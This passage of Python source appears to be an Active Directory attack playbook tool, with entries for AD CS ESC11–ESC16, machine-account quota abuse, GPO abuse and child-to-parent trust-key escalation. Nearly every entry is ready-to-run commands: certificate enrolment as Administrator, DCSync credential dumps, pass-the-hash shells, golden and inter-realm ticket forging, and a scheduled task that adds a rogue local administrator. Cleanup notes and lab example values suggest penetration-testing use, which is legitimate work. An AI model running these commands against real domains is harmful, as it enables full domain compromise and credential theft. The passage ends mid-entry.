            ('dcsync', 'FOLLOW-UP: the relayed cert is a DC machine account -> it has GetChangesAll -> DCSync',
             "export KRB5CCNAME=$(pwd)/<DC>.ccache\n"
             "impacket-secretsdump -k -no-pass {domain}/<DC>\\$@{dc_fqdn} -just-dc -outputfile /tmp/ntds\n"
             "# hash path instead of ccache:  impacket-secretsdump '{domain}/<DC>$@{dc_ip}' -hashes ':<DC_MACHINE_NT>' -just-dc -dc-ip {dc_ip}\n"
             "# -> krbtgt + Administrator hashes. Then PtH as Administrator:\n"
             "#   impacket-wmiexec -hashes ':<ADMIN_NT_FROM_DUMP>' '{domain}/Administrator@{dc_ip}'"),
        ],
    },
    followup=['Machine cert -> DCSync (if DC) or S4U. Same post-steps as ESC8.'],
    notes=['ESC11 is the RPC sibling of ESC8 (which relays to the HTTP /certsrv web endpoint).',
           'Reference: hackingarticles ESC11 / Compass Security "Relaying to ADCS over RPC".'],
)

A('ESC13',
    severity='HIGH', category='AD CS',
    description='Template with OID group link -> cert gives group membership.',
    where_to_find=['certipy-ad find -vulnerable (ESC13).'],
    inputs_needed={'--extra': 'template=<name>  ca=<CA>'},
    target_format={'CertTemplate': 'Template'},
    commands={
        'CertTemplate': [
            ('request', 'Request cert',
             "certipy-ad req -u {attacker}@{domain} -p '{password}' -dc-ip {dc_ip} -ns {dc_ip} -ca '{ca}' -template '{template}'"),
            ('auth', 'Auth with OID-linked group in ticket (-ns = DC nameserver, avoids DNS timeout)',
             "certipy-ad auth -pfx {attacker}.pfx -dc-ip {dc_ip} -ns {dc_ip}\n"
             "# certipy prints YOUR account's hash:  aad3b435...:<NT_HASH>  -> but the TGT/ccache now carries the OID-linked group."),
            ('pth', 'FOLLOW-UP: PtH as your user with the extracted hash (token carries the extra group)',
             "impacket-wmiexec -hashes ':<NT_HASH>' '{domain}/{attacker}@{dc_ip}'"),
            ('dcsync', 'FOLLOW-UP: ONLY if the OID-linked group is Domain Admins / grants DS-Replication -> DCSync',
             "export KRB5CCNAME=$(pwd)/{attacker}.ccache\n"
             "impacket-secretsdump -k -no-pass {domain}/{attacker}@{dc_fqdn} -just-dc -outputfile /tmp/ntds\n"
             "# (use the ccache, not -hashes: the group membership lives in the Kerberos ticket, not the NT hash)"),
        ],
    },
    followup=['If OID-linked group is Domain Admins -> game over. PtH with the extracted NT hash.'],
    notes=['SpecterOps 2023. Read-only enroll (no mutation) - no cleanup; an issued cert stays in the CA log.',
           'ca / template from: certipy-ad find -vulnerable -stdout (ESC13 flag shows the linked group OID).'],
)

A('ESC14',
    severity='HIGH', category='AD CS',
    description='GenericWrite on target user+GenericAll on cert template -> cross-user cert enrollment.',
    where_to_find=['Combination of GenericWrite on user + ESC9-like cert template.'],
    inputs_needed={'--extra': 'template=<name>  ca=<CA>  victim-user=<USER>'},
    target_format={'CertTemplate': 'Template'},
    commands={
        'CertTemplate': [
            ('write-altsecid', 'Write altSecurityIdentities / UPN on victim (needs GenericWrite on <VICTIM>)',
             "# RECORD the original value first so you can revert:\n"
             "nxc ldap {dc_ip} -u {attacker} -p '{password}' --query '(sAMAccountName=<VICTIM>)' --attributes userPrincipalName,altSecurityIdentities\n"
             "certipy-ad account -u {attacker}@{domain} -p '{password}' -dc-ip {dc_ip} -ns {dc_ip} -user <VICTIM> -upn Administrator@{domain} update"),
            ('request', 'Request cert',
             "certipy-ad req -u {attacker}@{domain} -p '{password}' -dc-ip {dc_ip} -ns {dc_ip} -ca '{ca}' -template '{template}'"),
            ('auth-as-admin', 'Auth maps to Administrator (PRINTS Administrator NT hash)',
             "certipy-ad auth -pfx {attacker}.pfx -username Administrator -domain {domain} -dc-ip {dc_ip} -ns {dc_ip}\n"
             "# certipy prints:  aad3b435b51404eeaad3b435b51404ee:<ADMIN_NT_HASH>"),
            ('pth-dcsync', 'FOLLOW-UP: PtH + DCSync as Administrator (DA) with that hash',
             "impacket-wmiexec -hashes ':<ADMIN_NT_HASH>' '{domain}/Administrator@{dc_ip}'\n"
             "impacket-secretsdump '{domain}/Administrator@{dc_ip}' -hashes ':<ADMIN_NT_HASH>' -just-dc -outputfile /tmp/ntds"),
            ('cleanup', 'CLEANUP: restore the victim UPN / altSecurityIdentities you changed',
             "certipy-ad account -u {attacker}@{domain} -p '{password}' -dc-ip {dc_ip} -ns {dc_ip} -user <VICTIM> -upn '<ORIGINAL_UPN>' update"),
        ],
    },
    followup=['Admin TGT.'],
    notes=['New ESC - 2024 SpecterOps. MUTATES the victim (UPN/altSecurityIdentities) - record and revert (last Option).',
           'ca / template from: certipy-ad find -vulnerable -stdout.'],
)

A('ESC15',
    severity='CRITICAL', category='AD CS',
    description='CVE-2024-49019 "EKUwu" - a schema V1 template (e.g. WebServer) lets the enrollee '
                'inject Application Policies. Inject Client Authentication -> use the cert to auth as any user.',
    where_to_find=['certipy-ad find -vulnerable -stdout : a Schema Version 1 template you can enroll in.',
                   'Classic target: the built-in "WebServer" template when enrollable.'],
    inputs_needed={'--extra': 'template=<V1_TEMPLATE e.g. WebServer>  ca=<CA>'},
    target_format={'CertTemplate': 'Schema V1 template'},
    commands={
        'CertTemplate': [
            ('find', 'Confirm a Schema V1 enrollable template',
             "certipy-ad find -u {attacker}@{domain} -p '{password}' -dc-ip {dc_ip} -ns {dc_ip} -vulnerable -enabled -stdout | grep -iB2 'Schema Version.*1'"),
            ('request', 'Inject Client Auth application policy + request as Administrator (certipy v5 native)',
             "# <ADMIN_SID> = Administrator objectSid: nxc ldap {dc_ip} -u {attacker} -p '{password}' --query '(sAMAccountName=Administrator)' --attributes objectSid\n"
             "certipy-ad req -u {attacker}@{domain} -p '{password}' -dc-ip {dc_ip} -ns {dc_ip} -target {dc_ip} "
             "-ca '{ca}' -template '{template}' -upn Administrator@{domain} -sid '<ADMIN_SID>' "
             "-application-policies 'Client Authentication'"),
            ('auth', 'Auth with the cert -> TGT + NT hash (certipy PRINTS the hash here)',
             "certipy-ad auth -pfx administrator.pfx -dc-ip {dc_ip} -ns {dc_ip}\n"
             "# certipy prints:  aad3b435b51404eeaad3b435b51404ee:<ADMIN_NT_HASH>"),
            ('pth-dcsync', 'FOLLOW-UP: PtH + DCSync as Administrator (DA) with that hash',
             "impacket-wmiexec -hashes ':<ADMIN_NT_HASH>' '{domain}/Administrator@{dc_ip}'\n"
             "impacket-secretsdump '{domain}/Administrator@{dc_ip}' -hashes ':<ADMIN_NT_HASH>' -just-dc -outputfile /tmp/ntds"),
        ],
    },
    followup=['Admin TGT + NT hash. Same post-steps as ESC1.'],
    notes=['Needs certipy v5 (native -application-policies). CVE-2024-49019, patched Nov 2024; '
           'many V1 templates (WebServer) remain enrollable.',
           'If auth maps weakly instead of by UPN, chain the -sid like ESC1.'],
)

A('ESC16',
    severity='CRITICAL', category='AD CS',
    description='CA has the szOID SID security extension DISABLED globally -> issued certs carry no '
                'SID binding, so a UPN-swap (ESC9/ESC10-style) maps to a privileged account.',
    where_to_find=['certipy-ad find -stdout : CA shows the security extension disabled '
                   '("Disable Extension List" contains the szOID_NTDS_CA_SECURITY_EXT OID).'],
    inputs_needed={'--extra': 'template=<enrollable Client-Auth template>  ca=<CA>  victim=<low-priv you control>'},
    target_format={'CA': 'CA name'},
    commands={
        'CA': [
            ('detect', 'Spot the disabled SID extension on the CA',
             "certipy-ad find -u {attacker}@{domain} -p '{password}' -dc-ip {dc_ip} -ns {dc_ip} -stdout | grep -i 'security extension'"),
            ('swap-upn', 'Set your controlled account UPN to the victim (needs GenericWrite on it)',
             "certipy-ad account -u {attacker}@{domain} -p '{password}' -dc-ip {dc_ip} -ns {dc_ip} -user <VICTIM> -upn Administrator@{domain} update"),
            ('request', 'Enroll a normal Client-Auth cert as that account',
             "certipy-ad req -u <VICTIM>@{domain} -p '<VICTIM_PASS>' -dc-ip {dc_ip} -ns {dc_ip} -target {dc_ip} -ca '{ca}' -template '{template}'"),
            ('restore-auth', 'Restore UPN, then auth -> maps to Administrator (PRINTS Administrator NT hash)',
             "certipy-ad account -u {attacker}@{domain} -p '{password}' -dc-ip {dc_ip} -ns {dc_ip} -user <VICTIM> -upn <VICTIM>@{domain} update\n"
             "certipy-ad auth -pfx <VICTIM>.pfx -username Administrator -domain {domain} -dc-ip {dc_ip} -ns {dc_ip}\n"
             "# certipy prints:  aad3b435b51404eeaad3b435b51404ee:<ADMIN_NT_HASH>"),
            ('pth-dcsync', 'FOLLOW-UP: PtH + DCSync as Administrator (DA) with that hash',
             "impacket-wmiexec -hashes ':<ADMIN_NT_HASH>' '{domain}/Administrator@{dc_ip}'\n"
             "impacket-secretsdump '{domain}/Administrator@{dc_ip}' -hashes ':<ADMIN_NT_HASH>' -just-dc -outputfile /tmp/ntds"),
        ],
    },
    followup=['Same as ESC9 - the missing SID extension is what makes the UPN swap work.'],
    notes=['ESC16 is a CA-wide version of ESC9. Requires certipy v5. See ESC9/ESC10 for the UPN-swap mechanics.'],
)


# -------------------- CATEGORY 7: Computer Account --------------------

A('MachineAccountQuota',
    severity='MEDIUM', category='Computer account abuse',
    description='Create up to 10 computers per user by default. Enables RBCD / Shadow Creds.',
    where_to_find=['LDAP: ms-DS-MachineAccountQuota on domain object.'],
    inputs_needed={'--extra': 'computer-name=<NEWPC$>  computer-pass=<pass>'},
    target_format={'any': 'Not needed.'},
    commands={
        'any': [
            ('check-maq', 'Check current MAQ (nxc module is the quick path)',
             "nxc ldap {dc_ip} -u {attacker} -p '{password}' -M maq\n"
             "# or raw: nxc ldap {dc_ip} -u {attacker} -p '{password}' --query '(objectClass=domain)' 'ms-DS-MachineAccountQuota'"),
            ('add', 'Create new computer (impacket, default Kali)',
             "impacket-addcomputer '{domain}/{attacker}:{password}' -dc-ip {dc_ip} -computer-name 'ATTACKER$' -computer-pass 'Attack123!'"),
            ('add-bloodyad', 'ALT: bloodyAD / nxc add-computer (default Kali)',
             "bloodyAD -d {domain} -u {attacker} -p '{password}' --host {dc_ip} add computer ATTACKER 'Attack123!'\n"
             "# or: nxc smb {dc_ip} -u {attacker} -p '{password}' -M add-computer -o NAME=ATTACKER PASSWORD=Attack123!"),
            ('verify', 'Verify auth works',
             "nxc smb {dc_ip} -u ATTACKER\\$ -p 'Attack123!'"),
            ('rbcd-use', 'Use for RBCD attack',
             "# See AllowedToAct attack - use ATTACKER$ as delegate-from"),
            ('cleanup', 'CLEANUP: delete the computer account you created',
             "impacket-addcomputer '{domain}/{attacker}:{password}' -dc-ip {dc_ip} -computer-name 'ATTACKER$' -delete\n"
             "# ALT: bloodyAD -d {domain} -u {attacker} -p '{password}' --host {dc_ip} remove object 'ATTACKER$'"),
        ],
    },
    followup=['Chain to AllowedToAct, Shadow Creds, or Resource Delegation.'],
    notes=['Creator becomes OWNER of new computer -> full control over it.',
           'CLEANUP: delete the machine account afterwards (last Option) - document the name you used.',
           'If MAQ=0 or you lack SeMachineAccountPrivilege, addcomputer fails - use Shadow Creds on an existing computer instead.'],
)


# -------------------- CATEGORY 8: GPO Abuse ---------------------------

A('GPO',
    severity='CRITICAL', category='GPO abuse',
    description='GenericAll/GenericWrite on GPO -> inject scheduled task to all affected machines.',
    where_to_find=['BloodHound: GenericAll/Write on GPO node. GPO GUID in Properties.'],
    inputs_needed={
        '-t': 'GPO GUID or DN.',
        '--target-type': 'GPO.',
    },
    target_format={'GPO': GPO_TARGET_FORMAT},
    examples=[
        "python3 adchain.py lookup GPO -s jackie -t 31B2F340-016D-11D2-945F-00C04FB984F9 --target-type GPO -d SUB.POSEIDON.YZX --dc-ip 192.168.112.162 -p 'Pwned123!'",
    ],
    commands={
        'GPO': gpo_exploit_block(include_gpb_config=True) + [
            ('SharpGPOAbuse', 'ALT: Windows foothold (--GPOName takes the DISPLAY name, not the GUID)',
             INSTALL['SharpGPOAbuse'] + "\n"
             "SharpGPOAbuse.exe --AddComputerTask --TaskName 'Update' --Author 'NT AUTHORITY\\SYSTEM' --Command 'cmd.exe' --Arguments '/c net user tmp_svc Pwned123! /add && net localgroup Administrators tmp_svc /add' --GPOName '<GPO_DISPLAY_NAME>'"),
        ],
    },
    followup=['Local admin (METHOD A) or Domain Admin (METHOD B) on machines the GPO applies to.',
              'METHOD A -> secretsdump -use-vss (LOCAL admin cannot DCSync: ERROR_DS_DRA_BAD_DN).',
              'METHOD B -> secretsdump -just-dc (you are now DA). Document and revert all changes.'],
    notes=['Task runs as SYSTEM. GPO must be LINKED to an OU/Site/Domain to take effect.',
           'pyGPOAbuse.py -gpo-id takes the GUID (BH distinguishedname CN={GUID}), NOT the display name. '
           'SharpGPOAbuse.exe --GPOName takes the display name.',
           'GPO refresh: DCs ~5 min, member hosts 90 min (+0-30 random). -f forces append if '
           'ScheduledTasks.xml already exists; --cleanup removes the task afterwards.',
           'Any new user created MUST be documented and removed afterwards.'],
)


# -------------------- CATEGORY 9: Trusts / Cross-forest ---------------

A('TrustKey',
    severity='CRITICAL', category='Trusts',
    description='Child -> parent domain escalation via the inter-realm trust key. '
                'Dump the trust account hash on the CHILD, forge an inter-realm ticket with '
                'parent Enterprise Admins (-519) in ExtraSIDs, DCSync the PARENT. Full chain, 3 methods.',
    where_to_find=[
        'BloodHound: ParentChild / SameForestTrust edge from child to parent (see SameForestTrust).',
        'secretsdump of the CHILD shows the trust account: an entry named <PARENT_NETBIOS>$ '
        '(e.g. POSEIDON$) with aes256/aes128/rc4 keys - THAT is the inter-realm trust key.',
        "nxc: nxc ldap {dc_ip} -u {attacker} -p '{password}' --dc-list   (all DCs + trust info; '-M enum_trusts' was removed in nxc 2026).",
    ],
    inputs_needed={
        '-s <attacker>' : 'A Domain Admin / DCSync-capable principal on the CHILD domain.',
        '-t <domain>'   : 'The CHILD domain as a DN (e.g. DC=SUB,DC=POSEIDON,DC=YZX). NOT the dotted FQDN.',
        '--target-type' : 'Domain.',
        '-d <domain>'   : 'CHILD FQDN (e.g. SUB.POSEIDON.YZX).',
        '--dc-ip'       : 'CHILD DC IP (you DCSync this one first).',
        '-p / -H'       : 'CHILD DA password or NT hash.',
        '--extra parent-domain=<FQDN>'  : 'PARENT domain FQDN (e.g. POSEIDON.YZX).',
        '--extra parent-dc-ip=<IP>'     : 'PARENT DC IP (e.g. 192.168.112.161).',
        '--extra parent-dc-fqdn=<FQDN>' : 'PARENT DC FQDN (e.g. DC01.POSEIDON.YZX). Auto-derived if parent-domain given.',
        '--extra parent-sid=<SID>'      : 'PARENT domain SID (get from child LDAP trustedDomain object if lookupsid fails).',
        '--extra child-sid=<SID>'       : 'CHILD domain SID (from lookupsid on child DC).',
        '--extra trust-key-aes=<HEX>'   : 'Inter-realm trust AES256 key (from DCSync POSEIDON$ account).',
        '--extra trust-key-rc4=<HEX>'   : 'Inter-realm trust RC4/NT key (from DCSync POSEIDON$ account).',
        '--extra child-krbtgt=<HEX>'    : 'Child krbtgt NT hash (for METHOD C golden ticket).',
    },
    target_format={'Domain': DOMAIN_TARGET_FORMAT + ' This is the CHILD domain; the PARENT is named inline.'},
    examples=[
        "python3 adchain.py lookup TrustKey -s administrator -t 'DC=SUB,DC=POSEIDON,DC=YZX' --target-type Domain -d SUB.POSEIDON.YZX --dc-ip 192.168.112.162 -p 'Pwned123!' --extra parent-domain=POSEIDON.YZX --extra parent-dc-ip=192.168.112.161 --extra parent-sid=S-1-5-21-1190331060-1711709193-932631991 --extra child-sid=S-1-5-21-4168247447-1722543658-2110108262 --extra trust-key-aes=2618b7c5368e0265beeb5ac94fc9aa5019b16756550165d31378f03d84b006f8 --extra child-krbtgt=80f23a248d39b8cb93df3a4a2f4199a1",
    ],
    commands={
        'Domain': [
            ('setup', 'STEP 0 - /etc/hosts + clock sync (WITHOUT THIS, every Kerberos step fails)',
             "# HOW TO GET DC HOSTNAMES: run nxc smb <IP> and look at the banner:\n"
             "#   nxc smb 192.168.112.162 → 'name:DC02' → DC02.sub.poseidon.yzx\n"
             "#   nxc smb 192.168.112.161 → 'name:DC01' → DC01.poseidon.yzx\n"
             "# Add BOTH to /etc/hosts (Kerberos NEEDS FQDNs that resolve — IP alone = silent fail):\n"
             "echo '{dc_ip}  {dc_fqdn} {domain}' | sudo tee -a /etc/hosts\n"
             "echo '{parent_dc_ip}  {parent_dc_fqdn} {parent_domain}' | sudo tee -a /etc/hosts\n"
             "# clock skew must be < 5 min or every Kerberos step throws KRB_AP_ERR_SKEW:\n"
             "sudo ntpdate {dc_ip}\n"
             "# verify BOTH resolve (if ping fails → /etc/hosts is wrong → fix it before continuing):\n"
             "ping -c1 {dc_fqdn} && ping -c1 {parent_dc_fqdn}"),
            ('dump-trust', 'STEP 1 - DCSync the CHILD -> dump the inter-realm trust key + child krbtgt',
             "impacket-secretsdump '{domain}/{attacker}:{password}@{dc_ip}' -just-dc -outputfile /tmp/child_ntds\n"
             "\n"
             "# FIND THE TRUST KEY — the trust account is named {parent_netbios}$ (e.g. POSEIDON$).\n"
             "# It is the entry whose name = the OTHER domain's NetBIOS name + $. NOT a machine account like DC01$.\n"
             "grep -iE '{parent_netbios}\\$' /tmp/child_ntds.ntds /tmp/child_ntds.ntds.kerberos 2>/dev/null\n"
             "\n"
             "# OUTPUT — 3 lines for the trust account. COPY the FULL hex from each relevant line:\n"
             "#\n"
             "#   {parent_netbios}$:1103:aad3b435b51404ee:01196f308a81e26264eb41dbb4b3e668:::   ← NTLM line\n"
             "#                                          ^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^\n"
             "#                                          THIS = RC4/NT trust key (32 hex chars after last ':')\n"
             "#                                          → ticketer -nthash 01196f308a81e26264eb41dbb4b3e668   (FALLBACK)\n"
             "#\n"
             "#   {parent_netbios}$:aes256-cts-hmac-sha1-96:2618b7c5368e0265beeb5ac94fc9aa5019b16756550165d31378f03d84b006f8\n"
             "#                                             ^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^\n"
             "#                                             THIS = AES256 trust key (64 hex chars)\n"
             "#                                             → ticketer -aesKey 2618b7c5368e...   (USE THIS — preferred)\n"
             "#                                             ⚠ COPY ONLY THE HEX — do NOT include 'aes256-cts-hmac-sha1-96:' prefix!\n"
             "#                                               WRONG: -aesKey aes256-cts-hmac-sha1-96:2618b7c5...\n"
             "#                                               RIGHT: -aesKey 2618b7c5368e0265beeb5ac94fc9aa5019b167...\n"
             "#\n"
             "#   {parent_netbios}$:aes128-cts-hmac-sha1-96:69c985205083...   ← AES128 (SKIP — not used)\n"
             "#\n"
             "# ⚠ ALWAYS USE AES256 (-aesKey). Use RC4 (-nthash) ONLY if AES gives KDC_ERR_ETYPE_NOSUPP.\n"
             "\n"
             "# FIND CHILD KRBTGT (needed for METHOD C golden ticket):\n"
             "grep -i 'krbtgt:' /tmp/child_ntds.ntds\n"
             "#\n"
             "#   krbtgt:502:aad3b435b51404ee:80f23a248d39b8cb93df3a4a2f4199a1:::   ← NTLM line\n"
             "#                               ^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^\n"
             "#                               THIS = child krbtgt NT hash (32 hex chars after last ':')\n"
             "#                               → METHOD C: ticketer -nthash 80f23a248d39b8cb93df3a4a2f4199a1"),
            ('get-sids', 'STEP 2 - get the CHILD SID and the PARENT SID',
             "# child SID (your domain):\n"
             "impacket-lookupsid '{domain}/{attacker}:{password}@{dc_ip}' 0 | grep -i 'Domain SID'   # -> {child_sid}\n"
             "# parent SID (point at a PARENT DC):\n"
             "impacket-lookupsid '{domain}/{attacker}:{password}@{parent_dc_ip}' 0 | grep -i 'Domain SID'   # -> {parent_sid}\n"
             "# If lookupsid on parent fails (STATUS_NO_LOGON_SERVERS = broken trust from pw reset):\n"
             "# Get parent SID from child LDAP trustedDomain object instead:\n"
             "nxc ldap {dc_ip} -u {attacker} -p '{password}' --query '(objectClass=trustedDomain)' 'flatName securityIdentifier trustPartner'\n"
             "# securityIdentifier comes as raw bytes — decode with:\n"
             "# python3 -c \"import struct; raw=b'<PASTE_BYTES>'; rev=raw[0]; c=raw[1]; auth=int.from_bytes(raw[2:8],'big'); subs=[struct.unpack_from('<I',raw,8+j*4)[0] for j in range(c)]; print('S-'+str(rev)+'-'+str(auth)+'-'+'-'.join(str(v) for v in subs))\""),

            # ---------- METHOD A ----------
            ('method-a-raisechild', 'METHOD A (automated) - impacket-raiseChild does the whole chain for you',
             "# NTLM / password (-target-exec = PARENT DC FQDN, e.g. DC01.poseidon.yzx):\n"
             "impacket-raiseChild '{domain}/{attacker}:{password}' -target-exec {parent_dc_fqdn}\n"
             "# Pass-the-Hash (no cleartext — use {attacker} NT hash from the DCSync output above):\n"
             "impacket-raiseChild -hashes :<CHILD_DA_NT> '{domain}/{attacker}' -target-exec {parent_dc_fqdn}\n"
             "\n"
             "# ⚠ STATUS_NO_LOGON_SERVERS? Trust is broken (you reset a machine password earlier).\n"
             "#   raiseChild uses NTLM which needs the trust to work. SKIP TO METHOD B or C instead —\n"
             "#   those forge Kerberos tickets offline and bypass the broken trust entirely.\n"
             "#   raiseChild also suggests '-k switch' but that often fails too on a broken trust.\n"
             "# ⚠ -target-exec needs the PARENT DC FQDN (DC01.poseidon.yzx), NOT the domain (poseidon.yzx)."),

            # ---------- METHOD B ----------
            ('method-b-manual', 'METHOD B (manual, MOST RELIABLE) - forge inter-realm referral TGT with the trust key',
             "# B1) Forge the inter-realm referral ticket. VALUES FROM PREVIOUS STEPS:\n"
             "#     -aesKey     = ONLY the 64-char hex from STEP 1 (NOT the 'aes256-cts-hmac-sha1-96:' prefix!)\n"
             "#     -domain-sid = CHILD SID from STEP 2 (impacket-lookupsid output)\n"
             "#     -extra-sid  = PARENT SID from STEP 2 + '-519' (Enterprise Admins)\n"
             "#     -spn        = krbtgt/{parent_domain}  ⚠ THIS IS THE PARENT DOMAIN (poseidon.yzx), NOT:\n"
             "#                   - NOT the DC FQDN (DC01.poseidon.yzx) — krbtgt is per-DOMAIN not per-host\n"
             "#                   - NOT the child domain (sub.poseidon.yzx) — you're forging TOWARD the parent\n"
             "#     -domain     = your CHILD domain (sub.poseidon.yzx) — where the ticket originates from\n"
             "impacket-ticketer -aesKey {trust_key_aes} -domain-sid {child_sid} -domain {domain} \\\n"
             "    -extra-sid {parent_sid}-519 -spn krbtgt/{parent_domain} Administrator\n"
             "#     (RC4 fallback: -nthash {trust_key_rc4} instead of -aesKey — only if AES gives KDC_ERR_ETYPE_NOSUPP)\n"
             "#     ticketer writes the ccache named after the principal -> Administrator.ccache\n"
             "export KRB5CCNAME=Administrator.ccache\n"
             "\n"
             "# B2) Exchange the referral TGT for a real service ticket in the PARENT with getST.\n"
             "#     -dc-ip points at the PARENT DC; it honors the referral and issues a usable CIFS TGS.\n"
             "impacket-getST -k -no-pass -spn CIFS/{parent_dc_fqdn} -dc-ip {parent_dc_ip} \\\n"
             "    '{parent_domain}/Administrator'\n"
             "#     getST writes a new ccache, principal-named -> Administrator.ccache (it overwrites B1's).\n"
             "export KRB5CCNAME=Administrator.ccache\n"
             "\n"
             "# B3) Shell / DCSync the parent. ⚠ TARGET = DC FQDN ({parent_dc_fqdn}), NOT the domain ({parent_domain})!\n"
             "impacket-psexec  -k -no-pass {parent_dc_fqdn}\n"
             "impacket-wmiexec -k -no-pass {parent_dc_fqdn}\n"
             "impacket-secretsdump -k -no-pass '{parent_domain}/Administrator@{parent_dc_fqdn}' -just-dc\n"
             "# ⚠ WRONG: @poseidon.yzx (domain) → silent 'Cleaning up' with no data\n"
             "# ⚠ RIGHT: @DC01.poseidon.yzx (DC FQDN from /etc/hosts) → dumps all hashes"),

            # ---------- METHOD C ----------
            ('method-c-golden', 'METHOD C (Golden Ticket + ExtraSIDs) - forge with the CHILD krbtgt, not the trust key',
             "# C1) Forge a golden ticket. PREFER AES256 (RC4 gives KDC_ERR_TGT_REVOKED on modern DCs):\n"
             "#     AES256 key = from STEP 1 grep: krbtgt:aes256-cts-hmac-sha1-96:<64_HEX_CHARS>\n"
             "impacket-ticketer -aesKey <CHILD_KRBTGT_AES256> -domain-sid {child_sid} -domain {domain} \\\n"
             "    -extra-sid {parent_sid}-519 Administrator\n"
             "# RC4 fallback (only if AES not available):\n"
             "# impacket-ticketer -nthash {child_krbtgt} -domain-sid {child_sid} -domain {domain} \\\n"
             "#     -extra-sid {parent_sid}-519 Administrator\n"
             "#     writes Administrator.ccache\n"
             "export KRB5CCNAME=Administrator.ccache\n"
             "\n"
             "# C2) DCSync the PARENT. CRITICAL: -dc-ip must point at the CHILD DC ({dc_ip}), NOT the parent,\n"
             "#     so the child KDC issues the inter-realm referral. Target host is still the PARENT DC:\n"
             "impacket-secretsdump -k -no-pass -dc-ip {dc_ip} \\\n"
             "    '{domain}/Administrator@{parent_dc_fqdn}' -just-dc\n"
             "# If you point -dc-ip straight at the parent DC with a child-forged TGT you get KDC_ERR_WRONG_REALM\n"
             "# (parent has no referral context). Route through the child DC instead (this line)."),

            ('pth-parent', 'FOLLOW-UP - PtH the parent Administrator you just dumped (full forest control)',
             "impacket-wmiexec -hashes ':<PARENT_ADMIN_NT>' '{parent_domain}/Administrator@{parent_dc_fqdn}'"),
        ],
    },
    followup=[
        'Child DCSync -> trust key / child krbtgt -> ExtraSIDs forge -> parent DCSync = Enterprise Admin (whole forest).',
        'METHOD A (raiseChild) is the fast path; METHOD B (manual referral) is the most reliable; '
        'METHOD C (child krbtgt golden) is the fallback when the trust account keys look stale.',
    ],
    notes=[
        'PREREQ: Domain Admin / DCSync on the CHILD domain (STEP 1 dumps the trust account hash first).',
        'Offline forgery (no DC write) - nothing to clean up, but DOCUMENT every forged inter-realm ticket.',
        'AES vs NTLM keys: prefer the AES256 trust key (-aesKey). Modern DCs (2019+/2025) often reject RC4 '
        'with KDC_ERR_ETYPE_NOSUPP, and an RC4-only forged ticket can trip encryption-downgrade detections. '
        'Use -nthash (RC4) only when AES is genuinely unavailable.',
        'Identify the trust account in DCSync output: it is the entry whose name is the OTHER domain NetBIOS '
        'name + "$" (e.g. POSEIDON$ when you dumped the child SUB). That PARENT$ line (its aes256 / rc4 keys) '
        'IS the inter-realm trust key - do NOT confuse it with the child machine accounts (DC01$, etc).',
        'BloodHound "Spoof SID History Blocked: FALSE" on the trust = SID filtering is NOT enforced, so the '
        'ExtraSIDs -519 injection WILL work. TRUE means filtering strips the injected SID and this chain dies '
        '(fall back to coercion/relay across the trust instead).',
        'KDC_ERR_WRONG_REALM: a CHILD golden ticket was presented straight to the PARENT DC with no referral. '
        'Fix: METHOD B (forge with -spn krbtgt/<PARENT_DOMAIN> then getST), or METHOD C with -dc-ip at the CHILD DC.',
        'STATUS_NO_LOGON_SERVERS: the DC trust is broken, usually because a machine/trust password was reset '
        '(e.g. you reset a computer account as a "last resort"). The DC cannot reach a logon server - wait for '
        'replication or use a different DC; a reset trust account also invalidates the key you dumped.',
        'KDC_ERR_TGT_REVOKED: DC rejected the golden ticket. Two causes: (a) you forged with RC4 (-nthash) '
        'but DC only accepts AES → re-forge with -aesKey (krbtgt AES256); (b) the krbtgt was actually rotated → '
        're-dump the CURRENT krbtgt and re-forge. Try AES FIRST (most common fix).',
        '⚠ TRUST DEATH RULE: if you reset a DC machine password (GenericAll → bloodyAD set password DC02$), '
        'the trust between child and parent DIES. You MUST do the ENTIRE chain in ONE run: '
        'reset pw → DCSync → forge golden ticket → DCSync parent → PtH — ALL IMMEDIATELY. '
        'If you pause between steps, the trust degrades and cross-domain auth stops working. '
        'If trust is already dead: REVERT THE LAB and redo in one shot.',
        '⚠ METHOD SELECTION: A (raiseChild) needs working trust → if STATUS_NO_LOGON_SERVERS, skip. '
        'B (trust key referral) needs parent DC to honor referrals → if BAD_INTEGRITY, skip. '
        'C (golden ticket + ExtraSIDs through child DC) is the last resort → if silent "Cleaning up...", trust is dead. '
        'Revert lab and redo.',
        'STATUS_USER_SESSION_DELETED: PAC validation failed on the target - the SID/ExtraSID combo in the '
        'ticket was rejected (wrong domain SID, wrong -519 root, or SID filtering after all). Re-check '
        '<CHILD_SID>/<PARENT_SID> and that -519 belongs to the FOREST ROOT (Enterprise Admins live there).',
        'The -domain is always the CHILD domain; -extra-sid is <PARENT_SID>-519 (Enterprise Admins live in the '
        'forest root). For a child-of-child, chain upward one trust at a time.',
    ],
)

A('SameForestTrust',
    severity='CRITICAL', category='Trusts',
    description='BloodHound SameForestTrust / ParentChild edge wrapper. Explains the edge; the '
                'exploitation chain lives in TrustKey (inter-realm trust-key escalation).',
    where_to_find=[
        'BloodHound CE: "SameForestTrust" edge (older BH: "ParentChild") between two Domain nodes '
        'in the SAME forest - typically child (SUB.POSEIDON.YZX) -> parent (POSEIDON.YZX).',
        "nxc ldap {dc_ip} -u {attacker} -p '{password}' --dc-list   (shows all DCs + trust info; '-M enum_trusts' was removed in nxc 2026).",
        'LDAP: a trustedDomain object with TRUST_ATTRIBUTE_WITHIN_FOREST set.',
    ],
    inputs_needed={
        '-t <domain>'   : 'Either domain DN - this edge is informational; the real work is in TrustKey.',
        '--target-type' : 'Domain.',
    },
    target_format={'Domain': DOMAIN_TARGET_FORMAT},
    examples=[
        "python3 adchain.py lookup SameForestTrust -s administrator -t 'DC=SUB,DC=POSEIDON,DC=YZX' --target-type Domain -d SUB.POSEIDON.YZX --dc-ip 192.168.112.162 -p 'Pwned123!'",
    ],
    commands={
        'Domain': [
            ('what-it-means', 'What the SameForestTrust / ParentChild edge means',
             "# SameForestTrust = a trust between two domains INSIDE one AD forest (e.g. child <-> parent).\n"
             "# It is TRANSITIVE and bidirectional, and the forest root domain holds Enterprise Admins.\n"
             "# Key BloodHound properties on the edge to read before you attack:\n"
             "#   - SID Filtering (SIDFilteringEnabled / 'Spoof SID History Blocked'):\n"
             "#       FALSE/not-enforced -> you CAN inject an ExtraSID (-519) across it. This is the\n"
